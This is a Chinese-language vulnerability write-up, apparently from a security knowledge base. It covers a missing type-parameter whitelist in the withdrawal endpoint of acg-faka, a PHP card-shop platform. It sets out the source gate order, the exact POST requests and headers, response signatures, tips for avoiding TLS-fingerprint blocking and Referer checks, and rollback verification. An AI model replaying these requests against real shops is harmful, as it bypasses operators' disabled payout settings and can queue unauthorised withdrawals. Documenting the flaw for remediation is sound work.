# acg-faka 提现接口 type 参数缺枚举白名单 → 绕过兑现方式开关与收款账户绑定校验

## 0. 指纹 / 适用面
- acg-faka（异次元发卡，PHP）：Cookie `ACG-SHOP` + `/user/api/<Controller>/<action>` 驼峰路由；会员会话 Cookie 名形如 `USER_SESSION`。
- 本条目针对 `/user/api/cash/submit`（会员端"兑现/提现申请"），源码 `app/Controller/User/Api/Cash.php::submit` + `app/Model/Bill.php`。
- 同产品其他面（免登录 index API、后台登录验证码 OCR）另见知识库其他条目，本条只讲 type 维度。

## 1. 源码门序（app/Controller/User/Api/Cash.php::submit）
```php
$type   = (int)$_POST['type'];
$amount = (float)$_POST['amount'];

amount <= 0                       → 「请输入要兑现的金额」
amount <  cash_min(本实例=1)      → 「最低兑现金额为1」
cash_cost 扣减计算
FundGuard::assert()               （未开 2FA 直接 return）
Throttle 10/60s
  if($type==0){ cash_type_alipay  != 1 → 「未启用支付宝兑现」; alipay == "" → 「您还没有绑定支付宝」 }
  elseif($type==1){ 微信同构 }
  elseif($type==2){ cash_type_balance != 1 → 「未启用兑现到可消费余额」 }
  elseif($type==3){ cash_type_usdt    != 1 → 「未启用USDT兑换」; wallet_address == "" → 「您还没有绑定钱包地址」 }
  ← ★ 没有 else 兜底，type ∉ {0,1,2,3} 时四个分支一个都不进
→ RiskContext hook → DB::transaction(serializable + User::lockForUpdate)
→ Bill::create($user,$amount,TYPE_SUB,"兑现",1)      // currency=1 扣 coin
→ Model/Bill.php: if ($user->coin < 0) throw new JSONException("硬币不足");
→ 生成 cash 记录（type==2 && !held 时 status=1 并回加 balance）
```

## 2. 前置条件
- 任意**已登录会员会话**（`USER_SESSION`；本测用自有 uid=5305）。
- Host 与 Referer 必须均等于站点域（`UserSession` 拦截器校验 `Referer host == HTTP_HOST`，否则回落 `当前页面会话失效`）。
- 客户端用 `python requests` + `trust_env=False`（该站按 TLS 指纹切断 curl，curl 会得到假阴性）。
- 账号 `coin` 为 0 时只能观察到**回滚**；要看到 cash 落库需 `coin ≥ 1`。

## 3. 三档实测分叉（同一账号、同一 amount=1、串行 ≥5.5s、零并发）
```bash
# ① 基线档：已关闭的兑现方式被配置门拦下
POST /user/api/cash/submit
type=0&amount=1&alipay=zzprobe<rand>%40example.com&name=<测试>
→ 200 / 43B / {"code":0,"msg":"未启用支付宝兑现"}

# ② 第二基线档
POST /user/api/cash/submit
type=2&amount=1
→ 200 / 52B / {"code":0,"msg":"未启用兑现到可消费余额"}

# ③ 决定性一步
POST /user/api/cash/submit
type=4&amount=1
→ 200 / 31B / {"code":0,"msg":"硬币不足"}
```
判据：三档在字节数（43/52/31）、md5、msg 三轴全不同。③ 的文案只能由 `Bill::create` 里的 `$user->coin < 0` 分支抛出 ⇒ 说明它已越过 `cash_min(1)` / `cash_cost` / 四个 type 配置门 / FundGuard / 频率闸，**真实抵达余额扣减层**；而 ① ② 在 type 分支就被拦下。同额同账号，唯一变量是 `type`。

请求头族（三档一致）：
```
Host: <站点域>
Referer: https://<站点域>/user/cash
Origin: https://<站点域>
X-Requested-With: XMLHttpRequest
Content-Type: application/x-www-form-urlencoded; charset=UTF-8
Cookie: USER_SESSION=<会话>; ACG-SHOP=<shop>; ACG_CSP=<csrf>
```

## 4. 零落库 / 回滚验证（意图判据：无现金记录、无负余额）
```bash
POST /user/api/cash/record   page=1&limit=20  → 200/41B {"code":200,"data":{"list":[],"total":0}}
POST /user/api/bill/data     page=1&limit=10  → 200/41B 与上【逐字节同 md5】{"code":200,"data":{"list":[],"total":0}}
```
两条回读与写前基线 md5 完全一致 ⇒ 无 cash 记录、无 SUB 账单；异常在 `$user->save()` 之前抛出、事务未提交，整体回滚，余额未被扣成负数。
⇒ 因此本条**不**按「超额/负余额提现」的资金缺陷定性，只按「type 参数缺枚举白名单 → 绕过业务配置门」定性。

## 5. 影响上界（如实，不外推）
- 绕过的是「运营方已关闭的兑现方式」这道配置门 + 收款账户绑定校验：本实例 `cash_type_alipay` / `cash_type_balance` 均关闭（分别回 43B/52B），运营方意图是完全禁止提现，`type=4` 仍能把兑现申请推进到余额扣减层。
- 本账号 `coin=0`，故 ③ 被 `coin<0` 硬闸挡下并整体回滚；**若账号 coin ≥ 1，源码路径会继续生成一条 card=4、status=0 的待人工审核 cash 记录（并扣 coin）**，即把已关闭的出款通道重新推入审核队列。
- 本轮**未产生任何资损**：写后两发回读均为空集基线，余额未变负。
- 定级 medium：属业务配置门绕过 + 潜在未授权出款申请通道，但需余额且需人工审核才可能出款。

## 6. 证伪条件
1) 若 `type=4&amount=1` 返回 43B/52B 类「未启用XX兑现」或 46B「请输入要兑现的金额」，而非 31B「硬币不足」，则"绕过 type 配置门"不成立；
2) 若 `Cash::submit` 源码存在 else 兜底或 `in_array($type,[0,1,2,3])` 前置白名单，则不成立；
3) 若写后 `cash/record` 或 `bill/data` 出现新记录，则回滚结论不成立。

## 7. 失败 / 假阴性常见原因
1. 用 curl → 该站按 TLS 指纹切断，必须 python requests `trust_env=False`。
2. Referer/Host 与站点域不一致 → 63B「当前页面会话失效」，误判"接口不存在"。
3. 未登录或会话过期 → 统一登录提示，看不到 31B。
4. 只看 HTTP 200 不看 msg/字节数 → 43B、52B、31B 三档会混为一谈。
5. 账号有余额时误以为"没写库" → 必须用 `cash/record` + `bill/data` 双回读对比写前 md5 才下结论。